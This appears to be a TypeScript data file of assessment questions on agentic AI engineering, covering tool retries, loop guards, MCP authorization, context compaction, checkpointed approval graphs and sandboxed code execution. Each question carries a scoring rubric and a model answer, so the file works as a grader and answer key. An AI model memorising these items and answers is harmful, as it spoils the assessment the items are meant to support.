import type { ServerQuestion } from '@vivavo/shared';

export const AGENTIC_AI_QUESTIONS: ServerQuestion[] = [
  // L1-1
  {
    id: 'agentic-l1-tool-idempotency',
    domainSlug: 'agentic-ai',
    topicSlug: 'tool-calling-execution',
    topicName: 'Tool Calling & Function Execution',
    level: 1,
    title: 'Preventing Duplicate Charges on Agent Tool Retries',
    prompt:
      'Your customer-support agent calls `issue_refund` and retries automatically after a 504 gateway timeout, accidentally refunding the customer twice. Fill in the missing safeguard in the tool wrapper and explain why it stops duplicate side effects.',
    constraints: ['Must handle network timeouts safely across retries', 'Must not require manual DB locking in the LLM prompt'],
    timeLimitSec: 45,
    hint: 'Think about a deterministic key passed to the payment API that binds one refund to one logical agent step.',
    diagram: {
      kind: 'code-cloze',
      title: 'tools/refund.py — Safe Side-Effect Wrapper',
      language: 'python',
      lines: [
        { lineNo: 1, code: 'def issue_refund(run_id: str, order_id: str, cents: int):', highlight: 'normal' },
        { lineNo: 2, code: '    idem_key = ___1___', highlight: 'blank' },
        { lineNo: 3, code: '    return payments.refund(order_id, cents, idempotency_key=idem_key)', highlight: 'focus' },
      ],
      blanks: [
        { id: 'b1', placeholder: '___1___', label: 'Deterministic idempotency key per run & order' },
      ],
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l1-idem-c1',
          label: 'Pass a deterministic idempotency key scoped to the run/order across retries',
          weight: 45,
          requiredSpecificity: 'Must specify generating a deterministic idempotency key (e.g. f"{run_id}:{order_id}") rather than a fresh random UUID per retry.',
          expectedConcepts: ['idempotency key', 'deterministic', 'run_id', 'same key on retry'],
        },
        {
          id: 'ag-l1-idem-c2',
          label: 'Explain how the downstream API deduplicates repeated requests after ambiguous timeouts',
          weight: 40,
          requiredSpecificity: 'Must explain that if the first request succeeded before the 504 timeout, the server recognizes the key and returns the cached result without executing a second charge.',
          expectedConcepts: ['deduplicate', '504 timeout', 'cached result', 'no duplicate charge'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l1-idem-b1',
          label: 'Distinguish read-only tools from mutating tools and require schema validation / HITL for high-value writes',
          weight: 15,
          requiredSpecificity: 'Mentions separating read vs write tools, validating inputs via Pydantic/JSON schema, or gating high-value refunds with Human-in-the-Loop approval.',
          expectedConcepts: ['read-only', 'mutating', 'HITL', 'human-in-the-loop', 'JSON schema'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l1-idem-rf1',
          label: 'Generates a fresh random UUID inside each retry or tells the LLM prompt not to retry',
          triggerPatterns: ['generate a new uuid on each retry', 'tell the prompt never retry', 'disable timeouts'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['prompt engineering alone', 'use a smarter model', 'just add logging'],
    },
    modelAnswer: {
      summary: 'Generate a deterministic idempotency key from `(run_id, order_id)` so retries deduplicate cleanly on the payment server.',
      fullAnswer: 'Set `idem_key` to a deterministic idempotency key derived from the logical action such as `f"{run_id}:{order_id}"`—never a new random UUID per retry. When a 504 timeout hides that the first refund already committed, the payment server recognizes the same idempotency key on retry and returns the cached outcome instead of executing a duplicate refund. In production, separate read-only from mutating tools, validate tool arguments with strict JSON schemas, and require a Human-in-the-Loop approval gate for high-value refunds.',
      keyElements: [
        { id: 'ke1', phrase: 'deterministic idempotency key', category: 'mechanism', explanation: 'Ensures retries map to the exact same server-side operation.' },
        { id: 'ke2', phrase: 'never a new random UUID per retry', category: 'tradeoff', explanation: 'Random keys per retry defeat deduplication.' },
        { id: 'ke3', phrase: 'returns the cached outcome instead of executing a duplicate refund', category: 'concept', explanation: 'Core server-side guarantee against timeout double-execution.' },
      ],
    },
  },
  // L1-2
  {
    id: 'agentic-l1-react-loop-cap',
    domainSlug: 'agentic-ai',
    topicSlug: 'reasoning-acting-patterns',
    topicName: 'Reasoning & Acting Patterns',
    level: 1,
    title: 'Bounding a ReAct Loop Against Infinite Tool Retries',
    prompt:
      'Look at this ReAct agent loop where the model keeps calling `search_kb` when no matching document exists. Fill in the missing loop guard and explain how ReAct cycles work and how to stop runaway execution.',
    constraints: ['Must prevent infinite loops and unbounded token spend', 'Must preserve graceful fallback output'],
    timeLimitSec: 45,
    hint: 'Identify the Thought-Action-Observation cycle and the hard stop condition before invoking the LLM again.',
    diagram: {
      kind: 'pipeline-flow',
      title: 'ReAct Agent Execution Cycle',
      stages: [
        { id: 's1', label: 'Thought (LLM Plan)', detail: 'Select next tool & args', status: 'normal' },
        { id: 's2', label: '___1___', detail: 'Hard step/token/duplicate guard', status: 'blank' },
        { id: 's3', label: 'Action (Tool Call)', detail: 'Execute validated function', status: 'normal' },
        { id: 's4', label: 'Observation', detail: 'Append structured result to state', status: 'normal' },
      ],
      annotation: 'Without a pre-execution budget & loop guard, empty observations trigger infinite Thought -> Action cycles.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l1-react-c1',
          label: 'Identify the missing max-steps / token-budget and duplicate-tool-call circuit breaker',
          weight: 45,
          requiredSpecificity: 'Must specify enforcing a hard max_steps limit (and/or token budget) plus detecting repeated identical tool calls before executing the action.',
          expectedConcepts: ['max steps', 'step limit', 'circuit breaker', 'duplicate tool call', 'token budget'],
        },
        {
          id: 'ag-l1-react-c2',
          label: 'Explain the ReAct Thought-Action-Observation cycle and graceful exit behavior',
          weight: 40,
          requiredSpecificity: 'Must explain that ReAct alternates reasoning, tool invocation, and observation feedback, and should return a bounded fallback/abstention when limits are hit.',
          expectedConcepts: ['thought', 'action', 'observation', 'fallback', 'abstain'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l1-react-b1',
          label: 'Contrast ReAct with Plan-and-Execute or Reflexion when tasks require upfront multi-step planning',
          weight: 15,
          requiredSpecificity: 'Explains that Plan-and-Execute separates upfront planning from execution to reduce redundant per-step LLM calls, or Reflexion adds explicit self-critique.',
          expectedConcepts: ['Plan-and-Execute', 'Reflexion', 'upfront plan', 'self-critique'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l1-react-rf1',
          label: 'Relies only on a prompt sentence asking the LLM not to loop infinitely',
          triggerPatterns: ['just tell the model not to loop', 'no max step limit needed', 'let it run until done'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['increase context window', 'use higher temperature', 'trust the agent'],
    },
    modelAnswer: {
      summary: 'Insert a hard circuit breaker enforcing max steps, token budgets, and duplicate tool-call detection before executing actions.',
      fullAnswer: 'The missing stage is a deterministic circuit breaker that enforces a hard max steps cap, a cumulative token budget, and duplicate tool-call detection before running the action. In a ReAct loop, the model alternates Thought, Action, and Observation; if a tool keeps returning empty results, an unbounded loop burns tokens indefinitely. When a duplicate call or step limit triggers, inject a stop signal and return a graceful abstention or partial answer. For complex predictable tasks, consider Plan-and-Execute to separate upfront planning from execution and cut per-step LLM overhead.',
      keyElements: [
        { id: 'ke1', phrase: 'deterministic circuit breaker', category: 'mechanism', explanation: 'Enforces loop bounds in code outside the LLM.' },
        { id: 'ke2', phrase: 'max steps cap, a cumulative token budget, and duplicate tool-call detection', category: 'metric', explanation: 'Three essential runaway stop conditions.' },
        { id: 'ke3', phrase: 'alternates Thought, Action, and Observation', category: 'concept', explanation: 'Defines the core ReAct feedback loop.' },
      ],
    },
  },
  // L2-1
  {
    id: 'agentic-l2-mcp-auth-scope',
    domainSlug: 'agentic-ai',
    topicSlug: 'mcp-integrations',
    topicName: 'Model Context Protocol (MCP) & Integrations',
    level: 2,
    title: 'Diagnosing Over-Privileged MCP Server Tool Exposure',
    prompt:
      'Your internal assistant connects to a shared Model Context Protocol (MCP) server using a single admin service account. Audit the MCP handshake log, diagnose the security and tool-selection failures, and explain the exact MCP architecture fix.',
    constraints: ['Must enforce per-user authorization', 'Must keep tool discovery crisp and bounded'],
    timeLimitSec: 60,
    hint: 'Look at both the credential scope on the MCP server and the 140 exposed tools dumped into the LLM context.',
    diagram: {
      kind: 'terminal-log',
      title: 'MCP Client -> Server Tool Discovery & Execution Log',
      command: 'mcp-inspector --server corp-tools-prod --trace',
      environment: 'prod-agent-gateway',
      lines: [
        { ts: '09:14:02', level: 'info', text: 'tools/list -> returned 142 tools (38,400 schema tokens injected into prompt)' },
        { ts: '09:14:03', level: 'warn', text: 'Auth: static BEARER=svc_superadmin_rw (shared across all end users)' },
        { ts: '09:14:05', level: 'error', text: 'tools/call: db_drop_staging_table invoked by intern_user_42 -> HTTP 200 OK' },
      ],
      callout: 'Shared superadmin token + 142 unfiltered tools caused both privilege escalation and massive schema token bloat.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l2-mcp-c1',
          label: 'Replace shared superadmin credentials with per-user OAuth / delegated least-privilege tokens',
          weight: 45,
          requiredSpecificity: 'Must explain passing user-scoped delegated tokens (OAuth/OIDC) to the MCP server and enforcing RBAC/least privilege server-side before tool execution.',
          expectedConcepts: ['least privilege', 'per-user', 'delegated auth', 'OAuth', 'RBAC', 'not shared admin'],
        },
        {
          id: 'ag-l2-mcp-c2',
          label: 'Eliminate the 142-tool schema bloat via dynamic/scoped tool discovery and read/write separation',
          weight: 40,
          requiredSpecificity: 'Must note that dumping 142 tool schemas (38k tokens) degrades tool-selection accuracy and latency; filter tools by user role/intent or use dynamic discovery.',
          expectedConcepts: ['38,400', 'tool selection', 'filter tools', 'dynamic discovery', 'read-only'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l2-mcp-b1',
          label: 'Require Human-in-the-Loop confirmation and immutable audit logging for destructive MCP tools',
          weight: 15,
          requiredSpecificity: 'Mentions HITL approval gates for destructive writes plus audit trails logging `(user_id, tool, args, outcome)`.',
          expectedConcepts: ['HITL', 'approval gate', 'audit log', 'destructive'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l2-mcp-rf1',
          label: 'Relies on system prompt instructions to prevent interns from calling admin tools',
          triggerPatterns: ['tell the prompt interns cannot drop tables', 'keep the shared admin key', 'hide it in system prompt'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['zero trust buzzword without token scoping', 'just use a bigger model'],
    },
    modelAnswer: {
      summary: 'Enforce per-user delegated OAuth/RBAC inside the MCP server, filter exposed tools dynamically to avoid 38k-token bloat, and gate destructive writes with HITL.',
      fullAnswer: 'Two critical defects appear in the MCP trace. First, using a static shared superadmin token violates the principle of least privilege and lets low-privilege users execute destructive admin tools; fix this with per-user delegated OAuth credentials and server-side RBAC enforcement before every `tools/call`. Second, returning all 142 tool schemas injects 38,400 tokens into every prompt, which balloons cost and degrades tool-selection precision; filter exposed tools by user role and task intent using dynamic tool discovery, and require Human-in-the-Loop approval plus audit logging for destructive actions.',
      keyElements: [
        { id: 'ke1', phrase: 'per-user delegated OAuth credentials and server-side RBAC', category: 'mechanism', explanation: 'Enforces real authorization outside the LLM.' },
        { id: 'ke2', phrase: 'filter exposed tools by user role and task intent', category: 'tradeoff', explanation: 'Cuts 38k-token schema bloat and boosts tool precision.' },
        { id: 'ke3', phrase: 'Human-in-the-Loop approval plus audit logging', category: 'concept', explanation: 'Protects irreversible write operations.' },
      ],
    },
  },
  // L2-2
  {
    id: 'agentic-l2-working-memory-bloat',
    domainSlug: 'agentic-ai',
    topicSlug: 'short-term-working-memory',
    topicName: 'Short-Term & Working Memory',
    level: 2,
    title: 'Fixing Context Window Collapse in Long Multi-Turn Agents',
    prompt:
      'Your coding agent degrades sharply after turn 8 as raw tool outputs fill 95% of its context window and latency spikes 5x. Diagnose the memory curve and design a working-memory compaction strategy that preserves critical state.',
    constraints: ['Must bound context growth across 30+ turns', 'Must retain exact error traces and file paths'],
    timeLimitSec: 60,
    hint: 'Compare naive FIFO truncation against structured scratchpad pruning and rolling summarization.',
    diagram: {
      kind: 'metric-chart',
      title: 'Agent Success Rate vs Prompt Token Growth Across Turns',
      chartType: 'line',
      xLabel: 'Turn',
      yLabel: 'Score / %',
      series: [
        {
          name: 'Context Used %',
          color: '#F43F5E',
          points: [
            { x: 'T2', y: 18 },
            { x: 'T6', y: 54 },
            { x: 'T10', y: 89, anomaly: true },
            { x: 'T14', y: 98, anomaly: true },
          ],
        },
        {
          name: 'Task Accuracy %',
          color: '#10B981',
          points: [
            { x: 'T2', y: 91 },
            { x: 'T6', y: 86 },
            { x: 'T10', y: 52, anomaly: true },
            { x: 'T14', y: 31, anomaly: true },
          ],
        },
      ],
      callout: 'Raw tool stdout pushed context to 98% by Turn 14, crashing task accuracy from 91% to 31%.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l2-mem-c1',
          label: 'Identify unbounded raw tool-output accumulation causing context rot and latency spikes',
          weight: 40,
          requiredSpecificity: 'Must explain that appending verbose raw tool logs every turn fills the window, triggers lost-in-the-middle degradation, and inflates prefill latency/cost.',
          expectedConcepts: ['raw tool output', 'context bloat', 'lost in the middle', 'prefill latency'],
        },
        {
          id: 'ag-l2-mem-c2',
          label: 'Combine selective scratchpad pruning with rolling summarization and pinned structured state',
          weight: 45,
          requiredSpecificity: 'Must describe keeping recent turns verbatim, compressing older turns via rolling summary, pruning stale tool stdout (storing full artifacts externally by reference), and pinning key state (goal, file paths, constraints).',
          expectedConcepts: ['rolling summarization', 'sliding window', 'prune', 'artifact reference', 'structured state'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l2-mem-b1',
          label: 'Explain prompt-cache prefix preservation when compacting history',
          weight: 15,
          requiredSpecificity: 'Notes that mutating earlier turns every step invalidates KV prefix cache; compact at explicit checkpoints/boundaries to preserve prefix-cache hits.',
          expectedConcepts: ['prefix cache', 'KV cache', 'checkpoint boundary', 'cache invalidation'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l2-mem-rf1',
          label: 'Suggests randomly dropping early system instructions or simply moving to a 1M token window with raw dumps',
          triggerPatterns: ['drop the system prompt', 'just use 1 million context and dump everything', 'never summarize'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['vectorize every single word', 'just add more GPUs'],
    },
    modelAnswer: {
      summary: 'Prune stale raw tool outputs to external artifact references, apply rolling summarization at checkpoints, and pin structured task state.',
      fullAnswer: 'Accuracy collapses from 91% to 31% because appending verbose raw tool stdout on every turn causes context bloat, lost-in-the-middle attention dilution, and quadratic prefill cost. Fix working memory by pinning a compact structured state block (goal, active file paths, verified facts), keeping the last few turns verbatim in a sliding window, offloading bulky raw tool logs to external artifact IDs the agent can re-read on demand, and running rolling summarization at explicit turn boundaries so you also preserve LLM KV prefix caching instead of invalidating the cache on every single turn.',
      keyElements: [
        { id: 'ke1', phrase: 'pinning a compact structured state block', category: 'mechanism', explanation: 'Prevents loss of critical file paths and constraints.' },
        { id: 'ke2', phrase: 'offloading bulky raw tool logs to external artifact IDs', category: 'tradeoff', explanation: 'Eliminates stdout bloat while keeping data retrievable.' },
        { id: 'ke3', phrase: 'preserve LLM KV prefix caching', category: 'metric', explanation: 'Avoids re-prefilling the entire prompt every turn.' },
      ],
    },
  },
  // L3-1
  {
    id: 'agentic-l3-state-graph-checkpoint',
    domainSlug: 'agentic-ai',
    topicSlug: 'state-machines-graph-orchestration',
    topicName: 'State Machines & Graph Orchestration',
    level: 3,
    title: 'Designing a Cyclic State Graph with Checkpointing & HITL Pause',
    prompt:
      'Design a stateful graph orchestrator (LangGraph-style) for an automated cloud-remediation agent that diagnoses incidents, proposes Terraform patches, pauses for engineer approval, and resumes safely even if the worker pod restarts during a 4-hour approval wait.',
    constraints: ['Approval wait can last up to 24 hours', 'Worker pods are ephemeral and may restart at any time', 'No duplicate Terraform applies'],
    timeLimitSec: 90,
    hint: 'Think about persisted graph state checkpoints, interrupt-before-write edges, and state reducers.',
    diagram: {
      kind: 'pipeline-flow',
      title: 'Durable Stateful Agent Graph with HITL Interrupt',
      stages: [
        { id: 's1', label: 'Diagnose Node', detail: 'Read metrics & logs', status: 'normal' },
        { id: 's2', label: 'Patch Planner', detail: 'Generate Terraform diff', status: 'normal' },
        { id: 's3', label: 'HITL Interrupt', detail: 'In-memory pause loses state on pod restart!', status: 'bug' },
        { id: 's4', label: 'Apply & Verify', detail: 'Conditional retry edge', status: 'normal' },
      ],
      annotation: 'Holding approval state in worker RAM loses the graph on pod restart and risks duplicate applies.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l3-graph-c1',
          label: 'Persist typed graph state checkpoints to durable storage (Postgres/Redis) keyed by thread_id before interrupting',
          weight: 45,
          requiredSpecificity: 'Must specify serializing the full state checkpoint after every superstep into durable storage so the worker frees compute immediately and any new pod can resume via thread_id + checkpoint_id.',
          expectedConcepts: ['checkpoint', 'Postgres', 'durable storage', 'thread_id', 'resume'],
        },
        {
          id: 'ag-l3-graph-c2',
          label: 'Define explicit conditional edges, state reducers, and an idempotent apply node after human approval',
          weight: 40,
          requiredSpecificity: 'Must describe interrupt-before-apply gating, typed state reducers for cyclic retry loops, and idempotent Terraform plan-hash verification on resume.',
          expectedConcepts: ['interrupt', 'conditional edge', 'state reducer', 'idempotent', 'approval'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l3-graph-b1',
          label: 'Support time-travel debugging / human state edits before resume and staleness checks against live infra drift',
          weight: 15,
          requiredSpecificity: 'Notes letting reviewers edit the proposed patch in the checkpoint state and re-validating infrastructure drift after a 4-hour wait before applying.',
          expectedConcepts: ['time-travel', 'edit state', 'drift check', 'stale plan'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l3-graph-rf1',
          label: 'Keeps an open async sleep/HTTP connection in worker memory waiting 4 hours for approval',
          triggerPatterns: ['sleep in memory until approved', 'keep the pod alive waiting', 'hold the socket open for 4 hours'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['just use microservices', 'infinite retries', 'blockchain state'],
    },
    modelAnswer: {
      summary: 'Persist graph state checkpoints to Postgres after each step, interrupt cleanly before the Apply node, and verify plan-hash idempotency on resume.',
      fullAnswer: 'Never hold a 4-hour approval wait in worker RAM. Model the agent as a typed state graph with deterministic state reducers and durable checkpointing to Postgres keyed by `thread_id` and `checkpoint_id` after every node transition. Configure an explicit HITL interrupt edge immediately before the Apply node: the worker persists the checkpoint, emits a webhook/Slack approval card, and releases compute immediately. When the engineer approves hours later, any stateless worker reloads the checkpoint, checks for infrastructure drift against the saved Terraform plan hash for idempotency, supports human state edits or time-travel replay if rejected, and executes Apply with bounded conditional retry edges.',
      keyElements: [
        { id: 'ke1', phrase: 'durable checkpointing to Postgres keyed by `thread_id`', category: 'mechanism', explanation: 'Survives pod restarts across multi-hour waits.' },
        { id: 'ke2', phrase: 'explicit HITL interrupt edge immediately before the Apply node', category: 'concept', explanation: 'Enforces human approval structurally in the graph.' },
        { id: 'ke3', phrase: 'checks for infrastructure drift against the saved Terraform plan hash', category: 'tradeoff', explanation: 'Prevents stale or duplicate applies after long waits.' },
      ],
    },
  },
  // L3-2
  {
    id: 'agentic-l3-multi-agent-context-isolation',
    domainSlug: 'agentic-ai',
    topicSlug: 'context-isolation-handoffs',
    topicName: 'Context Isolation & Handoff Protocols',
    level: 3,
    title: 'Eliminating Token Explosion Across Multi-Agent Handoffs',
    prompt:
      'Your 4-agent research team (Supervisor -> Web Scraper -> SQL Analyst -> Report Writer) averages 92,000 input tokens and 14 seconds per query because every agent forwards the full raw conversation history. Inspect the trace and redesign the handoff protocol.',
    constraints: ['Cut token spend by >= 70%', 'Prevent context pollution between specialist agents'],
    timeLimitSec: 90,
    hint: 'Look at what crosses the boundary between Supervisor and each specialist worker.',
    diagram: {
      kind: 'trace-capture',
      title: 'Multi-Agent Handoff Trace — Quadratic Token Bloat',
      serviceName: 'research-supervisor',
      totalDurationMs: 14100,
      traceId: 'tr_ma4c88e2',
      spans: [
        { id: 's-root', label: 'supervisor.run (92k total prompt toks)', service: 'supervisor', startMs: 0, durationMs: 14100, depth: 0, status: 'error', detail: '$0.38/query' },
        { id: 's-web', label: 'web_agent (appends 28k raw HTML)', service: 'web-worker', startMs: 300, durationMs: 3900, depth: 1, status: 'warning', detail: 'Raw DOM dumped to shared state' },
        { id: 's-sql', label: 'sql_agent (reads 28k HTML + 18k CSV)', service: 'sql-worker', startMs: 4400, durationMs: 4600, depth: 1, status: 'error', detail: 'Irrelevant HTML polluted SQL prompt' },
        { id: 's-rep', label: 'writer_agent (reads 46k raw history)', service: 'writer-worker', startMs: 9200, durationMs: 4700, depth: 1, status: 'blocked', detail: 'Hallucinated conflicting numbers' },
      ],
      callout: 'Passing shared raw message history makes SQL and Writer agents re-read 28k tokens of irrelevant HTML.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 75,
      mustHaveClaims: [
        {
          id: 'ag-l3-iso-c1',
          label: 'Replace shared raw message transcripts with narrow typed handoff contracts per sub-agent',
          weight: 45,
          requiredSpecificity: 'Must specify isolating each specialist worker in its own fresh context window receiving only a structured task spec + required schema fields, never raw upstream HTML/logs.',
          expectedConcepts: ['context isolation', 'scoped handoff', 'structured schema', 'fresh context', 'not raw history'],
        },
        {
          id: 'ag-l3-iso-c2',
          label: 'Store bulky raw artifacts externally and return concise validated summaries with citations to the Supervisor',
          weight: 40,
          requiredSpecificity: 'Must explain persisting raw HTML/CSV to an artifact store (object/session store) by URI and returning compact JSON facts + artifact pointers back to the supervisor.',
          expectedConcepts: ['artifact store', 'pointer', 'URI', 'concise JSON summary', 'parallel execution'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l3-iso-b1',
          label: 'Run independent specialist workers (Web + SQL) in parallel to cut wall-clock latency in half',
          weight: 15,
          requiredSpecificity: 'Notes that once Web and SQL contexts are isolated, the Supervisor can fan them out concurrently with deterministic state merging.',
          expectedConcepts: ['parallel', 'fan-out', 'concurrent', 'wall-clock latency'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l3-iso-rf1',
          label: 'Suggests merging all 4 agents into one giant shared prompt without trimming raw HTML',
          triggerPatterns: ['keep the full raw HTML in every agent', 'share one giant transcript', 'no need to isolate context'],
          penalty: -30,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['use a faster GPU', 'just upgrade model tier'],
    },
    modelAnswer: {
      summary: 'Isolate each sub-agent in a fresh context with typed handoff contracts, offload raw HTML/CSV to artifact pointers, and fan out independent workers in parallel.',
      fullAnswer: 'Sharing one raw message thread causes quadratic token bloat and context pollution because the SQL agent has no reason to read 28k tokens of scraped HTML. Enforce strict context isolation: give each specialist its own clean context window fed only a narrow typed handoff payload (subtask goal + needed IDs). Persist bulky raw HTML and CSV outputs into an external artifact store keyed by URI, and require each worker to return a compact validated JSON summary with source pointers to the Supervisor. Once Web and SQL workers are isolated, fan them out in parallel to cut both token cost by >75% and wall-clock latency nearly in half.',
      keyElements: [
        { id: 'ke1', phrase: 'strict context isolation', category: 'concept', explanation: 'Prevents irrelevant tool outputs from polluting downstream reasoning.' },
        { id: 'ke2', phrase: 'narrow typed handoff payload', category: 'mechanism', explanation: 'Defines minimal contract crossing sub-agent boundaries.' },
        { id: 'ke3', phrase: 'external artifact store keyed by URI', category: 'tradeoff', explanation: 'Keeps raw evidence auditable without paying prompt tokens every turn.' },
      ],
    },
  },
  // L4-1
  {
    id: 'agentic-l4-sandboxed-code-architecture',
    domainSlug: 'agentic-ai',
    topicSlug: 'sandboxed-code-execution',
    topicName: 'Sandboxed Code Execution',
    level: 4,
    title: 'Hardening a Multi-Tenant Code-Execution Agent Architecture',
    prompt:
      'Your enterprise analytics agent generates and executes Python on user CSVs. Inspect the live node telemetry showing CPU starvation, cross-tenant file access attempts, and metadata SSRF probes—then redesign the execution architecture.',
    constraints: ['Multi-tenant SaaS with untrusted CSVs & prompts', 'Zero cross-tenant data access or cloud IAM theft', 'Sub-2s cold start'],
    timeLimitSec: 120,
    hint: 'Tap each node to inspect kernel isolation, egress policies, and warm microVM pools.',
    diagram: {
      kind: 'architecture-graph',
      title: 'Vulnerable Shared-Container Code Execution Topology',
      nodes: [
        {
          id: 'api',
          label: 'Agent API Pod',
          sublabel: 'IAM Role Attached',
          type: 'service',
          x: 15,
          y: 50,
          status: 'warning',
          telemetry: { 'IAM': 's3:* + rds', 'P99': '3.4s' },
        },
        {
          id: 'runner',
          label: 'Shared Docker Runner',
          sublabel: 'exec() Pool',
          type: 'gpu',
          x: 52,
          y: 50,
          status: 'critical',
          telemetry: { 'Isolation': 'Shared Kernel', 'Egress': '0.0.0.0/0', 'Tmp': '/tmp shared' },
        },
        {
          id: 'meta',
          label: 'IMDS / Internal Net',
          sublabel: '169.254.169.254',
          type: 'alert',
          x: 86,
          y: 25,
          status: 'critical',
          telemetry: { 'Probes/hr': '14', 'Access': 'Reachable!' },
        },
        {
          id: 's3',
          label: 'Tenant Data Lake',
          sublabel: 'Multi-Tenant S3',
          type: 'db',
          x: 86,
          y: 75,
          status: 'warning',
          telemetry: { 'Mounts': 'Global creds', 'Audit': 'Missing' },
        },
      ],
      edges: [
        { from: 'api', to: 'runner', label: 'raw code', style: 'critical' },
        { from: 'runner', to: 'meta', label: 'SSRF', style: 'critical' },
        { from: 'runner', to: 's3', label: 'shared IAM', style: 'dashed' },
      ],
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 78,
      mustHaveClaims: [
        {
          id: 'ag-l4-sbx-c1',
          label: 'Isolate every execution in an ephemeral microVM / gVisor sandbox with no shared filesystem or host credentials',
          weight: 45,
          requiredSpecificity: 'Must replace shared Docker/exec() with kernel-isolated ephemeral microVMs (Firecracker/E2B/gVisor), per-execution read-only rootfs, cgroup CPU/RAM/timeout caps, and zero cloud IAM credentials inside the sandbox.',
          expectedConcepts: ['microVM', 'Firecracker', 'gVisor', 'ephemeral', 'no IAM credentials', 'cgroup'],
        },
        {
          id: 'ag-l4-sbx-c2',
          label: 'Enforce default-deny network egress (blocking IMDS 169.254.169.254) and stage only tenant-scoped input files',
          weight: 40,
          requiredSpecificity: 'Must explain blocking all outbound egress (especially link-local IMDS and internal VPC) and pre-staging only the authenticated tenant CSV via short-lived scoped presigned URLs outside the sandbox.',
          expectedConcepts: ['default-deny egress', '169.254.169.254', 'IMDS', 'tenant-scoped', 'presigned'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l4-sbx-b1',
          label: 'Maintain a warm pre-booted microVM snapshot pool to meet the sub-2s cold-start SLA',
          weight: 15,
          requiredSpecificity: 'Explains using Firecracker memory snapshots / warm standby microVM pools destroyed immediately after single-tenant use to hit <200ms startup without reusing dirty state.',
          expectedConcepts: ['warm pool', 'snapshot', 'single-use', 'cold start'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l4-sbx-rf1',
          label: 'Relies on Python AST/regex keyword blacklists or restricted __builtins__ inside the shared container',
          triggerPatterns: ['block os and subprocess with regex', 'use restricted builtins in exec', 'AST filter is enough'],
          penalty: -35,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['just use Kubernetes pods', 'tell the LLM to write safe code'],
    },
    modelAnswer: {
      summary: 'Replace shared Docker exec() with single-use warm-pooled microVMs (Firecracker/gVisor), default-deny egress blocking IMDS, zero embedded IAM creds, and pre-staged tenant files.',
      fullAnswer: 'A shared Docker container with host IAM credentials and open egress allows any prompt-injected CSV to steal cloud tokens via IMDS (`169.254.169.254`) or read sibling tenants in `/tmp`. Redesign the runner around kernel-isolated, single-use ephemeral microVMs (Firecracker/E2B or gVisor) with strict CPU, memory, and execution timeouts, read-only root filesystems, and zero cloud credentials mounted inside the sandbox. Enforce default-deny network egress to block IMDS and internal VPC access completely; fetch only the authenticated tenant CSV outside the sandbox and inject it into the VM filesystem before execution. To satisfy the sub-2s cold-start SLA without reusing dirty state, maintain a warm pre-booted microVM snapshot pool and destroy each VM immediately after one run.',
      keyElements: [
        { id: 'ke1', phrase: 'single-use ephemeral microVMs (Firecracker/E2B or gVisor)', category: 'mechanism', explanation: 'Provides hardware/kernel-level tenant isolation.' },
        { id: 'ke2', phrase: 'default-deny network egress to block IMDS', category: 'concept', explanation: 'Eliminates SSRF and credential exfiltration.' },
        { id: 'ke3', phrase: 'warm pre-booted microVM snapshot pool', category: 'tradeoff', explanation: 'Achieves sub-second startup while guaranteeing clean single-use isolation.' },
      ],
    },
    followUpPrompt: 'What happens if a malicious user uploads a 2GB zip-bomb CSV designed to exhaust disk or memory inside the pre-staging step before the microVM even boots?',
  },
  // L4-2
  {
    id: 'agentic-l4-long-term-memory-retrieval',
    domainSlug: 'agentic-ai',
    topicSlug: 'long-term-memory-systems',
    topicName: 'Long-Term Memory Systems',
    level: 4,
    title: 'Preventing Stale & Cross-User Leakage in Agent Long-Term Memory',
    prompt:
      'Your enterprise copilot stores past conversations in a shared vector memory store. Inspect the memory retrieval heatmap showing stale preferences overriding new instructions and cross-tenant memory bleed—redesign episodic, semantic, and procedural memory.',
    constraints: ['Strict tenant & user ACL isolation', 'Fresh facts must supersede stale memories', 'Sub-100ms retrieval'],
    timeLimitSec: 120,
    hint: 'Separate episodic logs from mutable semantic facts, add temporal decay/versioning, and filter ACLs before vector search.',
    diagram: {
      kind: 'matrix-heatmap',
      title: 'Long-Term Memory Retrieval Failure Rate by Memory Type',
      xAxisLabel: 'Failure Mode',
      yAxisLabel: 'Memory Layer',
      colLabels: ['Stale Fact %', 'ACL Leak %', 'Noise %'],
      rowLabels: ['Episodic', 'Semantic', 'Procedural'],
      values: [
        [24, 9, 41],
        [48, 12, 18],
        [15, 2, 11],
      ],
      unit: '%',
      highlightCell: {
        row: 1,
        col: 0,
        note: '48% stale semantic facts because conflicting user preferences were appended instead of upserted/versioned',
      },
